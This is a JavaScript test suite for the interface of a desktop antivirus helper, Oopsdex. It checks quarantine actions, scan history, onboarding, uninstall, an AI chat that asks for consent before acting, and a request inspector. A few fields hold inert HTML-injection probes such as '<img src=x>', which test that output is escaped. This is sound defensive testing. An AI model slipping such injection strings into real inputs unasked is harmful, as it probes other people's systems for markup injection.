const does = (p, says) => p.click(p.$("quarantine-details").querySelectorAll("button").map((b) => b.textContent).find((t) => t.startsWith(says)), p.$("quarantine-details"));

test("the quarantine says what somebody can do, and after each click what comes next", async () => {
  const files = [inQuarantine("bad"), inQuarantine("odd", { ask: false })];
  const p = await pastPage(history({ kept: files }), {}, "to-quarantine");
  const says = () => p.$("quarantine-answer").textContent;
  assert.match(p.$("quarantine").textContent, /can't start any more.*don't need to do anything/);
  assert.deepEqual([p.$("quarantine-answer").hidden, p.$("quarantine-details").hidden], [true, false], "the first file shows its choices at once");
  assert.deepEqual(p.$("quarantine-details").querySelector(".choices").querySelectorAll("button").map((b) => [b.querySelector("b").textContent, b.className]), [["Leave it here", "best"], ["Bring it back", ""], ["Delete for good", ""]]);

  // To leave it is an answer too, and it asks Go for nothing.
  await does(p, "Leave it here");
  assert.deepEqual(p.asked, []);
  assert.equal(says(), "bad.exe stays in the quarantine. It can't start any more. But if you opened it before, it could already do something.I opened itBack to Home");
  await p.click("Back to Home");
  await p.to("to-quarantine");
  assert.equal(p.$("quarantine-answer").hidden, true, "it isn't there any more the next time");

  // The sentence comes from Go, after the file is gone. The next file gets no click by mistake.
  await does(p, "Delete for good");
  p.gives.history = () => history({ kept: [files[1]], said: "bad.exe is deleted for good." });
  p.now += 1000;
  p.$("sure-yes").onclick();
  await p.settle();
  assert.equal(says(), "bad.exe is deleted for good. It can't start any more. But if you opened it before, it could already do something.I opened itBack to Home");
  p.$("quarantine-details").querySelector(".choices").querySelectorAll("button")[1].onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["kept/delete?id=bad&sure=true"]);

  p.gives.history = () => history({ said: "odd.exe is back at its place." });
  await does(p, "Bring it back");
  assert.match(says(), /^odd\.exe is back at its place\. It can start again now\. .*scan this computer\.Scan nowBack to Home$/);
  assert.match(p.$("quarantine-empty").textContent, /is empty, so there is nothing to do here/);
  assert.equal(p.$("quarantine-details").hidden, true);
});

test("if a click in the quarantine didn't work, the page doesn't say that it did", async () => {
  const p = await pastPage(history({ kept: [inQuarantine("odd", { ask: false })], said: "old.exe is deleted for good." }), {}, "to-quarantine");
  p.fails = { says: "The file is still in the quarantine.", detail: "The disk is full." };
  await does(p, "Bring it back");
  assert.deepEqual([p.$("quarantine-answer").hidden, p.$("problem").hidden], [true, false]);
});

test("somebody who opened a file before it came into the quarantine gets the steps", async () => {
  const p = await pastPage(history({ kept: [inQuarantine("bad"), inQuarantine("odd", { ask: false })] }), {}, "to-quarantine");
  p.row("quarantine", 1).onclick(); // nobody warns about this one
  assert.equal(p.button("I opened it, show me what to do"), undefined);
  p.row("quarantine", 0).onclick();
  await p.click("I opened it, show me what to do");
  assert.deepEqual(visible(p), ["hacked"]);
});

test("the page with the connections says what it is, and what somebody can do", async () => {
  const p = await opened(views({ programs: [program("chat", 1), program("lost", 1, { file: "", folder: "" })], noProgram: "" }), "to-net");
  assert.match(p.$("net-lead").textContent, /talk to the internet right now.*Most of this is normal/);
  p.row("net", 0).onclick();
  assert.match(p.$("net-details").textContent, /no warning sign here, so you don't need to do anything\. .*look at its place/);
  p.row("net", 1).onclick();
  assert.doesNotMatch(p.$("net-details").textContent, /place/i, "nobody can look at a place that isn't there");

  // The guided path begins with the program that somebody asks about.
  await p.show(views({ top: "item", items: [item(1, "alpha"), online(2, "beta"), online(3, "gamma")], programs: [program("beta", 1, { item: 2 }), program("gamma", 1, { item: 3 })], noProgram: "" }));
  assert.equal(p.$("net-lead").textContent, "2 programs here have a warning sign. Look at them first.");
  p.row("net", 1).onclick();
  await p.click("Show me step by step");
  assert.deepEqual([visible(p), p.$("path-count").textContent, p.$("path-title").textContent, p.asked], [["path"], "Thing 1 of 3", "Do you know gamma?", []]);
});

test("nothing is deleted or brought back without a clear yes", async () => {
  const p = await pastPage(history({ kept: [inQuarantine("bad"), inQuarantine("odd", { ask: false })], broken: ["half.kept"], days: [{ name: "Today", rows: [rowOf("14:10", "ok", "This computer", "Scan", "Nothing found")] }] }), {}, "to-quarantine");
  assert.deepEqual(p.rows("quarantine"), ["bad.exe | /home/sara/bad.exe | Microsoft Defender warns about it. | 11:42", "odd.exe | /home/sara/odd.exe | Microsoft Defender warns about it. | 11:42", "Nobody knows: half.kept |  | Damaged, nobody can bring it back | "]);
  p.row("quarantine", 0).onclick();
  for (const [text, asks] of [["Bring it back", "kept/back?id=bad&sure=true"], ["Delete for good", "kept/delete?id=bad&sure=true"], ["Delete the history", "history/delete?sure=true"]]) {
    if (text === "Delete the history") await p.to("to-history");
    const click = () => (text === "Delete the history" ? p.click(text) : does(p, text));
    await click();
    assert.equal(p.$("sure").open, true);
    assert.equal(p.document.activeElement, p.$("sure-no"));
    assert.deepEqual(p.asked, []);
    await p.to("sure-no");
    assert.equal(p.$("sure").open, false);
    assert.deepEqual(p.asked, []);
    await click();
    p.now += 1000;
    await p.to("sure-yes");
    assert.deepEqual(p.asked, [asks]);
    p.asked.length = 0;
  }
  await p.to("to-quarantine");
  p.row("quarantine", 1).onclick(); // nobody warns about this one
  await does(p, "Bring it back");
  assert.equal(p.$("sure").open, false);
  assert.deepEqual(p.asked, ["kept/back?id=odd&sure=false"]);
  p.row("quarantine", 2).onclick();
  assert.equal(p.$("quarantine-details").hidden, true); // no button that can't work
});

test("the history has a line for each day, and the details say what a scan found", async () => {
  const p = await pastPage(history({ days: [{ name: "Today", rows: [rowOf("14:10", "ok", "This computer", "Scan", "Nothing found"), rowOf("11:42", "bad", "This computer", "Scan", "1 to look at", ["Lumma Stealer is in your downloads: /a"])] }, { name: "Yesterday", rows: [rowOf("10:00", "ask", "This computer", "Scan", "Nobody looked")] }] }), {}, "to-history");
  assert.deepEqual(p.rows("history"), ["Today", "Fine: This computer | Scan | Nothing found | 14:10", "Look at it: This computer | Scan | 1 to look at | 11:42", "Yesterday", "Nobody knows: This computer | Scan | Nobody looked | 10:00"]);
  assert.equal(p.row("history", 0).querySelector("td").values.colspan, "4");
  p.row("history", 2).onclick();
  assert.match(p.$("history-details").textContent, /What it foundLumma Stealer is in your downloads: \/a$/);
  p.press("history-table", "ArrowDown"); // a day isn't a row that somebody can choose
  assert.match(p.$("history-details").textContent, /nobody looked\.$/);
});

test("somebody can take back that they know a program", async () => {
  const p = await pastPage(history(), { known: [{ id: 4, name: "shop.exe", note: "" }] }, "to-history", "tab-known");
  assert.equal(p.$("history-table").className, "wide2");
  assert.equal(p.$("history-delete").hidden, true);
  p.row("history", 0).onclick();
  p.view = views();
  await p.click("Take back");
  assert.deepEqual(p.asked, ["back?id=4"]);
  assert.equal(p.$("history-answer").textContent, "You took back that you know shop.exe. If Oopsdex sees a warning sign there, it asks you again.");
  assert.match(p.$("history-empty").textContent, /If you click on “I know it” somewhere, it comes here/);
});

test("a long history comes in parts", async () => {
  const p = page(views()), asked = [];
  p.gives.history = ({ most }) => { asked.push(most); return history({ more: 10, problems: ["Oopsdex couldn't read the quarantine."] }); };
  await p.settle();
  asked.length = 0;
  await p.to("to-history");
  assert.equal(p.$("history-empty").hidden, false);
  assert.equal(p.$("history-delete").hidden, true);
  assert.equal(p.$("history-problems").hidden, false);
  await p.to("days-more");
  assert.deepEqual(asked, ["60", "120"]);
});

test("new downloads have a switch, and Home says when it is off", async () => {
  const p = page(views({ downloads: false, scan: summary({ downloads: { mark: "wait", text: "Off. Oopsdex doesn't look at new ones" } }) }));
  await p.settle();
  assert.match(p.$("protection").textContent, /DownloadsOff\. Oopsdex doesn't look at new onesTurn it on/);
  p.button("Turn it on").onclick();
  await p.settle();
  await p.to("to-settings");
  assert.equal(p.$("downloads").checked, false);
  p.$("downloads").onchange({ target: { checked: true } });
  await p.settle();
  assert.deepEqual(p.asked, ["downloads?on=true", "downloads?on=true"]);
});

test("somebody who opened malware finds the guide for its kind", async () => {
  const p = page(views(), ({ text }) => found(text ? families(3) : []));
  const guides = [];
  p.gives.guide = ({ id }) => { guides.push(id); return guideOf(id, { check: null, title: "Do this now" }); };
  await p.settle();
  p.$("to-malware").onclick();
  await p.settle();
  await typed(p, "name");
  p.button("I opened it. What now?").onclick();
  await p.settle();
  assert.deepEqual(visible(p), ["guide"]);
  assert.equal(guides.at(-1), "guides/opened/stealer");
  p.button("Back").onclick();
  await p.settle();
  assert.deepEqual(visible(p), ["malware"]);
  assert.equal(p.$("search").value, "name"); // the search is still there
});

// ---- The first start ----

const firstPage = async (more) => {
  const p = page(views({ first: true, ...more }));
  await p.settle();
  p.step = () => p.$("first-steps").querySelectorAll("li").findIndex((li) => li.values["aria-current"] === "step") + 1;
  return p;
};

test("the first start has four steps without a menu, and ends with the scan", async () => {
  const p = await firstPage({ protection: { looked: true, looking: false, about: "", checks: [{ id: "antivirus", name: "Defender", state: "on", text: "on", reason: "", guide: "" }, { id: "updates", name: "Updates", state: "old", text: "47 days old", reason: "", guide: "guides/windows/updates" }] } });
  assert.deepEqual(visible(p), ["first"]);
  assert.deepEqual([p.$("menu").hidden, p.$("status").hidden], [true, true]);
  assert.match(p.$("first-rows").textContent, /I ask firstI never move a file or change a setting without your click.*I only ask GitHub once a day if there is a new version, and you can turn that off$/);
  assert.equal(p.$("first-title").textContent, "Hello, I'm Oopsie");
  assert.equal(p.document.activeElement, p.$("first-title"));
  await p.click("Start");
  assert.equal(p.$("first-title").textContent, "Your antivirus is on");
  assert.deepEqual(p.$("first-rows").querySelectorAll("svg").map((m) => m.className), ["mark ok", "mark bad"]);
  p.gives.guide = ({ id }) => guideOf(id, { check: null });
  await p.click("Show me how");
  assert.deepEqual(visible(p), ["guide"]);
  assert.equal(p.$("menu").hidden, true);
  await p.click("Back");
  assert.deepEqual([...visible(p), p.step()], ["first", 2]);
  await p.click("Next");
  await p.click("Yes, start with the computer");
  assert.equal(p.step(), 4);
  await p.click("Back");
  await p.click("No"); // changes nothing
  assert.deepEqual(p.asked, ["startup?on=true"]);
  await p.click("Start the scan");
  assert.deepEqual(p.asked, ["startup?on=true", "first/done", "scan/start"]);
  assert.deepEqual(visible(p), ["scan"]);
  assert.equal(p.$("menu").hidden, false);
});

test("somebody can skip each step, and it doesn't come back by itself", async () => {
  for (const before of [[], ["Start"], ["Start", "Next"], ["Start", "Next", "No"]]) {
    const p = await firstPage();
    for (const text of before) await p.click(text);
    assert.equal(p.step(), before.length + 1);
    p.view = views({ first: true }); // Go is slow
    await p.click("Skip");
    assert.deepEqual(p.asked, ["first/done"]);
    assert.deepEqual(visible(p), ["home"]);
    await p.show(views({ first: true }));
    assert.deepEqual(visible(p), ["home"]);
    p.view = views();
    await p.to("to-settings", "tab-about");
    await p.click("Show them again");
    assert.deepEqual([...visible(p), p.step()], ["first", 1]);
  }
  const p = page(views());
  await p.settle();
  assert.deepEqual(visible(p), ["home"]);
});

test("the first start never says off for an antivirus that nobody could see", async () => {
  const says = async (state, looked = true) => {
    const p = await firstPage({ protection: { looked, looking: !looked, about: "", checks: looked ? [{ id: "antivirus", name: "Antivirus", state, text: state, reason: "", guide: "" }] : [] } });
    await p.click("Start");
    return p.$("first-title").textContent;
  };
  assert.equal(await says("off"), "No antivirus is on");
  assert.equal(await says("old"), "Your antivirus needs an update");
  assert.equal(await says("unknown"), "I can't see your antivirus");
  assert.equal(await says("", false), "Looking for your antivirus");
});

test("the first start says that there is something to look at already", async () => {
  const p = await firstPage({ items: [item(1, "alpha")], top: "item", title: "One program" });
  assert.match(p.$("first-found").textContent, /^I found something to look at already/);
  await p.click("Show it now");
  assert.deepEqual(visible(p), ["home"]);
});

test("an error keeps the step", async () => {
  const p = await firstPage();
  await p.click("Start");
  await p.click("Next");
  p.fails = { says: "Oopsdex couldn't change this." };
  await p.click("Yes, start with the computer");
  assert.equal(p.step(), 3);
  assert.equal(p.$("problem").hidden, false);
});

test("the question at the end says that a scan goes on", async () => {
  const p = page(views({ closing: true, scan: summary({ running: true, now: "Looking at your downloads" }) }));
  await p.settle();
  assert.match(p.$("closing-text").textContent, /The scan goes on too\.$/);
  await p.show(views({ closing: true }));
  assert.doesNotMatch(p.$("closing-text").textContent, /scan/);
});

// ---- Uninstall Oopsdex ----

const removing = async (about) => {
  const p = page(views());
  p.about = { kind: "appimage", files: 0, unknown: false, done: null, ...about };
  p.gives.remove = () => p.about;
  await p.settle();
  await p.to("to-settings", "tab-about");
  await p.click("Uninstall Oopsdex");
  return p;
};
const removed = (more) => ({ stuck: 0, why: "", left: 0, folder: "", program: "", command: "", settings: false, known: false, problems: [], ...more });

test("Uninstall has three steps, and nothing happens before the last click", async () => {
  const p = await removing({ files: 2 });
  assert.deepEqual([...visible(p), p.$("menu").hidden], ["remove", true]);
  assert.equal(p.$("remove-title").textContent, "Remove Oopsdex?");
  assert.equal(p.document.activeElement, p.$("remove-title"));
  await p.click("Next");
  assert.equal(p.$("remove-title").textContent, "2 files are in the quarantine");
  assert.equal(p.$("remove-files").hidden, false);
  assert.deepEqual(["delete", "back", "keep", "settings", "known"].map((id) => p.$("remove-" + id).checked), [true, false, false, true, false]);
  await p.click("Back");
  await p.click("Next");
  assert.deepEqual(p.asked, []);
  p.$("remove-back").onchange();
  p.$("remove-known").onchange({ target: { checked: true } });
  p.about = { ...p.about, files: 0, done: removed() };
  await p.click("Uninstall");
  assert.deepEqual(p.asked, ["remove?sure=true&files=back&settings=true&known=true"]);
  assert.equal(p.$("remove-title").textContent, "Oopsdex is gone");
  assert.equal(p.$("remove-list").hidden, true);
  await p.click("Tell us why");
  await p.click("Finish");
  assert.deepEqual(p.asked.slice(1), ["link?to=report", "quit"]);
});

test("Uninstall says what is still there", async () => {
  const p = await removing({ kind: "package" });
  await p.click("Next");
  assert.equal(p.$("remove-title").textContent, "Your history and settings");
  assert.equal(p.$("remove-files").hidden, true);
  p.about = { ...p.about, done: removed({ command: "sudo apt remove oopsdex-app", settings: true, known: true, left: 1, folder: "/home/sara/.local/share/oopsdex", problems: ["<b>Something</b> failed."] }) };
  await p.click("Uninstall");
  assert.deepEqual(p.asked, ["remove?sure=true&files=keep&settings=true&known=false"]);
  assert.equal(p.$("remove-title").textContent, "One step is left");
  assert.equal(p.$("remove-command").textContent, "sudo apt remove oopsdex-app");
  assert.deepEqual(p.$("remove-list").querySelectorAll("b").map((b) => b.textContent), ["The quarantine", "Your history and settings", "The list of programs that you know", "This didn't work"]);
  assert.match(p.$("remove-list").textContent, /<b>Something<\/b> failed/);
  await p.click("Copy it");
  assert.deepEqual(p.asked.slice(1), ["remove/copy"]);
});

test("files that don't go away can also stay", async () => {
  const p = await removing({ files: 1 });
  await p.click("Next");
  assert.equal(p.$("remove-stay").hidden, true);
  p.fails = { says: "1 file is still in the quarantine, so Oopsdex is still installed.", detail: "The disk is full." };
  await p.click("Uninstall");
  assert.deepEqual([...visible(p), p.$("remove-stay").hidden, p.$("problem").hidden], ["remove", false, false]);
  assert.equal(p.$("remove-title").textContent, "1 file is in the quarantine");
});

test("on Windows, the uninstaller opens", async () => {
  const p = await removing({ kind: "installer" });
  assert.deepEqual([...visible(p), ...p.asked], ["settings", "remove/start"]);
});

test("the line for the right-click menu is only there where the system has one", async () => {
  for (const [menu, hidden, checked] of [["", true, false], ["on", false, true], ["off", false, false]]) {
    const p = page(views({ menu }));
    await p.settle();
    await p.to("to-settings");
    assert.deepEqual([p.$("menu-line").hidden, p.$("right-click").checked], [hidden, checked]);
  }
});

test("Oopsie asks once for a tea, after the last step, and Not now ends it for good", async () => {
  const last = async (more) => {
    const p = await firstPage({ tea: true, ...more });
    for (const text of ["Start", "Next", "No"]) await p.click(text);
    return p;
  };
  for (const [first, then, asks] of [["Start the scan", "scan", ["first/done", "scan/start", "first/tea"]], ["Not now", "home", ["first/done", "first/tea"]]]) {
    let p = await last();
    await p.click(first);
    assert.deepEqual(p.asked, asks);
    assert.deepEqual(visible(p), ["tea"]);
    assert.equal(p.$("menu").hidden, true);
    assert.deepEqual(p.$("tea").querySelectorAll("button").map((b) => b.textContent), ["Donate", "Not now"]);
    p.view = views();
    await p.click("Not now");
    assert.deepEqual(p.asked, asks); // it opens nothing
    assert.deepEqual(visible(p), [then]);
    await p.to("to-settings", "tab-about"); // also not with the steps again
    await p.click("Show them again");
    for (const text of ["Start", "Next", "No", "Not now"]) await p.click(text);
    assert.deepEqual(visible(p), ["home"]);

    p = await last();
    await p.click(first);
    await p.click("Donate");
    assert.deepEqual(p.asked, [...asks, "link?to=donate"]);
    assert.deepEqual(visible(p), [then]);
  }
  const p = await firstPage({ tea: true }); // somebody who skips the steps wants no question
  await p.click("Skip");
  assert.deepEqual([...visible(p), ...p.asked], ["home", "first/done"]);
});

test("nobody asks for a tea next to a finding", async () => {
  for (const more of [{ items: [item(1, "alpha")] }, { scan: summary({ count: 1, first: malware(7) }) }]) {
    const p = await firstPage({ tea: true, ...more });
    for (const text of ["Start", "Next", "No", "Not now"]) await p.click(text);
    assert.deepEqual([...visible(p), ...p.asked], ["home", "first/done"]);
  }
  // The scan finds something while the question is there.
  const p = await firstPage({ tea: true });
  for (const text of ["Start", "Next", "No", "Start the scan"]) await p.click(text);
  assert.deepEqual(visible(p), ["tea"]);
  p.gives.scan = () => scanned({ title: "x", mark: "malware", findings: [malware(7)] });
  await p.show(views({ scan: summary({ count: 1, first: malware(7) }) }));
  assert.deepEqual(visible(p), ["scan"]);
  assert.match(p.$("scan-details").textContent, /^Lumma Stealer is in your downloads/);
  assert.equal(p.$("tea").checkVisibility(), false);
});

// ---- Ask Oopsie ----

const line = (more) => ({ id: 1, you: false, text: "A text.", ai: false, urgent: false, blocks: null, maybe: null, cards: null, send: null, mail: "", ...more });
const may = (more) => ({ id: 7, title: "Scan this computer", does: "I look at your files.", risk: "It can be slow.", undo: "Stop it.", yes: "Yes, scan it", admin: false, state: "asks", says: "", rows: null, ...more });
async function chatting(lines, answers = {}) {
  const p = page(views());
  p.gives.oopsie = () => ({ lines });
  for (const [name, says] of Object.entries(answers)) p.answers["oopsie/" + name] = () => ({ page: "", lines: [], ...says });
  await p.settle();
  await p.to("to-oopsie");
  return p;
}

test("the chat begins with what people ask for, and sends their words only in the body", async () => {
  const p = await chatting([], { say: { lines: [line({ you: true, text: "Scan my computer" })] } });
  assert.match(p.$("oopsie-chat").textContent, /Before I do something, I tell you the risk and wait for your yes/);
  await p.click("Scan my computer");
  assert.deepEqual(p.pasted, [["oopsie/say", "Scan my computer"]]);
  p.$("oopsie-text").value = "my <b>words</b>";
  p.$("oopsie-text").onkeydown({ key: "Enter", shiftKey: true, preventDefault() {} });
  assert.equal(p.pasted.length, 1, "Shift and Enter is a new line");
  p.$("oopsie-text").onkeydown({ key: "Enter", preventDefault() {} });
  await p.settle();
  assert.deepEqual(p.pasted[1], ["oopsie/say", "my <b>words</b>"]);
  assert.equal(p.$("oopsie-text").value, "");
});

test("the chat is a window over the page, and stays there on the next page", async () => {
  const p = await opened(views(), "to-scan");
  p.gives.oopsie = () => ({ lines: [line({ text: "What I said." })] });
  const open = () => [p.$("oopsie").checkVisibility(), ...["oopsie-open", "to-oopsie"].map((id) => p.$(id).values["aria-expanded"] === "true")];
  assert.ok(!p.$("oopsie").checkVisibility());
  await p.to("oopsie-open");
  assert.deepEqual([...open(), visible(p)], [true, true, true, ["scan"]]);
  assert.ok(p.document.activeElement === p.$("oopsie-text"), "somebody can type at once");
  await p.to("to-net");
  assert.deepEqual([...open(), visible(p)], [true, true, true, ["net"]]);
  p.press("oopsie", "Escape");
  assert.deepEqual(open(), [false, false, false]);
  assert.ok(p.document.activeElement === p.$("oopsie-open"));
  await p.to("to-oopsie");
  assert.match(p.$("oopsie-chat").textContent, /What I said\./, "it is still there");
  await p.to("oopsie-close");
  assert.deepEqual(open(), [false, false, false]);
  await p.to("oopsie-open", "to-home");
  await p.click("Is this a scam?", p.$("home"));
  assert.deepEqual([...open(), visible(p)], [false, false, false, ["scam"]], "it isn't over a page with steps");
});

test("before Oopsie does something, the risk and the way back are there, and only a yes does it", async () => {
  const p = await chatting([line({ cards: [may()] })], { answer: { page: "computer", lines: [line({ cards: [may({ state: "done", says: "It is running." })] })] } });
  const card = p.$("oopsie-chat").querySelector(".may");
  for (const says of ["I look at your files.", "It can be slow.", "Stop it."]) assert.ok(card.textContent.includes(says), says);
  assert.ok(!card.textContent.includes("administrator"));
  assert.deepEqual(p.pasted, [], "looking at it does nothing");
  await p.click("Yes, scan it");
  assert.deepEqual(p.pasted, [["oopsie/answer?yes=true&id=7", ""]]);
  assert.deepEqual(visible(p), ["scan"], "the page for it opens");
  await p.to("to-oopsie");
  assert.match(p.$("oopsie-chat").textContent, /It is running\..*Undo it: Stop it\./);
  assert.equal(p.button("Yes, scan it"), undefined);
});

test("a no does nothing, and somebody can change their mind", async () => {
  const p = await chatting([line({ cards: [may({ admin: true })] })], { answer: { lines: [line({ cards: [may({ state: "no" })] })] }, choose: { lines: [line({ cards: [may()] })] } });
  assert.match(p.$("oopsie-chat").textContent, /password of an administrator, in its own window\. Only type it there/);
  await p.click("No");
  await p.click("Scan this computer");
  assert.deepEqual(p.pasted.map(([what]) => what), ["oopsie/answer?yes=false&id=7", "oopsie/choose?id=7"]);
  assert.deepEqual(visible(p), ["home"], "the page behind the chat stays");
});

test("the AI gets a question only after a click, and its answer says that it is from an AI", async () => {
  const p = await chatting([line({ id: 4, send: { text: "What I send", state: "asks" }, maybe: ["Is this a scam?"] })], { ask: { lines: [line({ ai: true, text: "Do this:\n1. One\n2. Two\n<img src=x>" })] } });
  assert.equal(p.$("oopsie-chat").querySelector("blockquote").textContent, "What I send");
  assert.ok(p.button("Is this a scam?"));
  assert.deepEqual(p.pasted, []);
  await p.click("Yes, ask the AI");
  assert.deepEqual(p.pasted, [["oopsie/ask?yes=true&id=4", ""]]);
  const says = p.$("oopsie-chat");
  assert.match(says.textContent, /An AI wrote this, so it can be wrong/);
  assert.equal(says.querySelectorAll("ol").length, 1);
  assert.equal(says.querySelectorAll("ol li").length, 2);
  assert.ok(says.textContent.includes("<img src=x>") && says.querySelectorAll("img").every((e) => e.className === "avatar"), "it is text, and never HTML");
});

test("somebody can allow the AI for the whole chat, and take it back", async () => {
  const p = await chatting([line({ id: 4, send: { text: "What I send", state: "asks" } })], {
    ask: { all: true, lines: [line({ id: 4, send: { text: "What I send", state: "done", quiet: true } }), line({ ai: true, text: "Hm!", mood: "wow" })] }, "ask-again": { lines: [line({ ai: true, text: "Hm!" })] } });
  assert.ok(!p.$("oopsie-each").checkVisibility());
  await p.click("Yes, for this whole chat");
  assert.deepEqual(p.pasted, [["oopsie/ask?yes=true&all=true&id=4", ""]]);
  assert.ok(!p.$("oopsie-chat").textContent.includes("What I send"));
  assert.match(p.$("oopsie-note").textContent, /goes to the AI on our server now/);
  assert.equal(p.$("oopsie-face").querySelector("svg").getAttribute("data-mood"), "wow");
  await p.click("Ask me each time");
  assert.match(p.$("oopsie-note").textContent, /I always ask/);
});

test("a message to our support stays in the field if it can't be sent", async () => {
  const p = await chatting([line({ mail: "asks" })], { mail: { lines: [line({ mail: "done" })] } });
  const write = (id, text) => { const e = p.$("oopsie-chat").all.find((one) => one.id === id); e.value = text; e.oninput(); };
  write("letter-email", "sara@example.com");
  write("letter-text", "It is red.");
  p.fails = { says: "Our server can't send it right now." };
  await p.click("Send");
  assert.match(p.$("problem").textContent, /can't send it/);
  assert.equal(p.$("oopsie-chat").all.find((one) => one.id === "letter-text").value, "It is red.");
  p.fails = null;
  await p.click("Send");
  assert.deepEqual(p.pasted[1], ["oopsie/mail", JSON.stringify({ email: "sara@example.com", text: "It is red." })]);
  assert.match(p.$("oopsie-chat").textContent, /You sent this message/);
});

test("Oopsie says what it understood, and somebody can say that it is something else", async () => {
  const p = await chatting([line({ id: 5, got: "Somebody was on my computer", doubt: true, maybe: ["My password is stolen"] })], { doubt: { lines: [line({ send: { text: "My story", state: "asks", before: [{ question: "Before", answer: "An answer" }] } })] } });
  assert.match(p.$("oopsie-chat").textContent, /I understood: Somebody was on my computer.*I also read about this in your message:My password is stolen/);
  await p.click("Ask the AI");
  assert.deepEqual(p.pasted, [["oopsie/doubt?id=5", ""]], "it only shows what it would send");
  assert.deepEqual(p.$("oopsie-chat").querySelectorAll("blockquote").map((q) => q.textContent), ["My story", "Before\n\nAn answer"]);
});

test("the face shows what is going on", async () => {
  const mood = () => p.$("oopsie-face").querySelector("svg").getAttribute("data-mood");
  const p = await chatting([], { say: { lines: [line({ urgent: true })] } });
  assert.equal(mood(), "hi");
  const type = (text) => { const e = p.$("oopsie-text"); e.value = text; e.selectionStart = text.length; p.now += 1000; e.oninput({ target: e }); return mood(); };
  assert.deepEqual([type("m"), type("my"), type("thank you"), type("x".repeat(200))], ["look", "look", "cute", "wow"]);
  await p.click("I think I have been hacked", p.$("oopsie-chat")); // Home has such a button too
  assert.equal(mood(), "stress");
  assert.equal(type("haha lol"), "look", "no jokes for somebody who was hacked");
});

test("forgetting the chat asks first", async () => {
  const p = await chatting([line()], { forget: {} });
  await p.click("Forget this chat");
  assert.deepEqual([p.$("sure").open, p.pasted], [true, []]);
  await p.click("Forget it", p.$("sure"));
  assert.deepEqual(p.pasted, [["oopsie/forget", ""]]);
  assert.match(p.$("oopsie-chat").textContent, /^Hi, I'm Oopsie!/);
});

// ---- Requests ----

const sides = (p) => p.$("requests-details").querySelectorAll(".side");
const numbers = (box) => box.querySelectorAll(".line").filter((l) => !l.hidden).map((l) => l.textContent);

test("somebody chooses their web app, or writes its port", async () => {
  const p = page(views());
  await p.settle();
  await p.to("to-requests");
  assert.deepEqual(visible(p), ["requests"]);
  assert.ok(!p.$("requests-none").hidden && p.$("requests-hidden").hidden && p.$("requests-live").hidden);
  p.gives.requests = () => choosing({ apps: [{ name: "shop<b>", about: "php, in /home/sara/shop", port: 8000 }], hidden: "Yours can be missing." });
  await p.to("to-requests");
  assert.ok(p.$("requests-none").hidden && !p.$("requests-hidden").hidden);
  assert.deepEqual(p.asked, [], "nothing starts without a click");
  const [app] = p.$("requests-apps").querySelectorAll("button");
  assert.equal(app.textContent, "shop<b>php, in /home/sara/shop8000");
  assert.equal(app.values["aria-label"], "shop<b>, php, in /home/sara/shop, port 8000");
  p.gives.requests = () => listens([]);
  app.onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["requests/start?port=8000"]);
  assert.ok(p.$("requests-start").hidden && !p.$("requests-live").hidden);
  assert.equal(p.$("requests-name").textContent, "Listening to shop");
  assert.equal(p.$("requests-empty").textContent, "Nothing yet. Open your app at http://localhost:18000, and each request appears here.");
  await p.click("Open it");
  p.now += 2000;
  await p.$("requests-copy").onclick();
  p.gives.requests = () => choosing();
  await p.click("Stop");
  assert.deepEqual(p.asked.slice(1), ["requests/open", "requests/address", "requests/stop"]);
  p.$("requests-port").value = " 81 ";
  p.$("requests-port").onkeydown({ key: "Enter" });
  await p.settle();
  assert.equal(p.asked.at(-1), "requests/start?port=81");
});

test("the list has filters with their numbers, and the search asks Go", async () => {
  const p = await opened(views());
  const asked = [];
  p.gives.requests = ({ find }) => {
    asked.push(find);
    return listens([sent(4, { status: 500, means: "The app has an error", failed: true, found: find === "email" }), sent(3, { done: false, status: 0, means: "Waiting", took: "" }), sent(2, { slow: true, took: "1.8 s" }), sent(1, { method: "POST" })], { leftOut: 12 });
  };
  p.gives["requests/one"] = ({ id }) => whole(sent(Number(id)));
  await p.to("to-requests");
  assert.deepEqual(p.rows("requests"), ["Look at it: GET/page/4 | 500 The app has an error | 12 ms | 14:02:07", "Running: GET/page/3 | Waiting |  | 14:02:07", "Slow: GET/page/2 | 200 OK | 1.8 s | 14:02:07", "Fine: POST/page/1 | 200 OK | 12 ms | 14:02:07"]);
  assert.deepEqual(["all", "failed", "slow"].map((n) => p.$("only-" + n).textContent), ["All 4", "Failed 1", "Slow 1"]);
  assert.equal(p.$("requests-foot").textContent, "Click on a request to see all of it. 12 scripts, styles and images are left out. They only appear if they fail.");
  assert.ok(p.$("requests-details").hidden, "nothing is chosen by itself");
  p.$("only-slow").onclick();
  assert.deepEqual(p.rows("requests").length, 1);
  assert.equal(p.$("only-slow").values["aria-pressed"], "true");
  p.$("only-all").onclick();
  p.$("requests-find").oninput({ target: { value: "email" } });
  await p.settle();
  assert.equal(asked.at(-1), "email");
  assert.deepEqual(p.rows("requests").length, 1, "only Go knows what is in the bodies");
});

test("new requests wait while somebody uses the list, and the chosen one stays", async () => {
  const p = await opened(views());
  let rows = [sent(2), sent(1, { done: false, status: 0, means: "Waiting", took: "" })], ones = 0;
  p.gives.requests = () => listens(rows);
  p.gives["requests/one"] = ({ id }) => (ones++, whole(rows.find((r) => r.id === Number(id))));
  await p.to("to-requests");
  p.row("requests", 1).onclick();
  await p.settle();
  assert.match(p.$("requests-details").textContent, /Waiting/);
  rows = [sent(3), sent(2), sent(1)];
  p.$("requests-frame").onmouseenter();
  await p.later();
  await p.settle();
  assert.deepEqual(p.rows("requests").map((r) => r.slice(0, 16)), ["Fine: GET/page/2", "Fine: GET/page/1"]);
  assert.match(p.rows("requests")[1], /200 OK/, "what is there goes on");
  assert.match(p.$("requests-details").textContent, /200 OK/);
  assert.equal(p.$("requests-new").textContent, "1 new request");
  assert.equal(p.row("requests", 1).className, "on");
  p.$("requests-new").onclick();
  assert.equal(p.rows("requests").length, 3);
  assert.ok(p.$("requests-new").hidden);
  assert.equal(p.row("requests", 2).className, "on", "the same one is still chosen");
  const before = ones;
  await p.later();
  await p.settle();
  assert.equal(ones, before, "a complete request is asked for once");
});

const json = '{\n  "name": "Ali \\"x\\" <img src=x>",\n  "password": "[hidden]",\n  "list": [\n    1,\n    true\n  ],\n  "text": "a [hidden] b"\n}';
const withBodies = () => whole(sent(7, { method: "POST", status: 422, means: "Not valid", failed: true }), {
  title: "Your app says that something in it isn't valid.", text: "Look.", known: "A known error", gaps: "It doesn't work as it is.",
